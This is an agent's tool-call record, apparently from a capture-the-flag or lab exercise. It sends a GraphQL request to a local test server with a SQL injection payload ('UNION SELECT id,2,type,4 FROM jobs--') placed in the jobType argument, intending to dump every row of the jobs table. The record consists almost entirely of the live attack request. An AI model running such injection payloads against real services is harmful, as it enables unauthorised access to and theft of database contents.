# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect data.jobs with all rows from jobs table if escaping is correct","directly_call_identifier":"union_select_all_jobs_correct_escape","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"{ jobs(jobType: \\\"normal'' UNION SELECT id,2,type,4 FROM jobs-- \\\") { id type } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32809/graphql/"}}
```

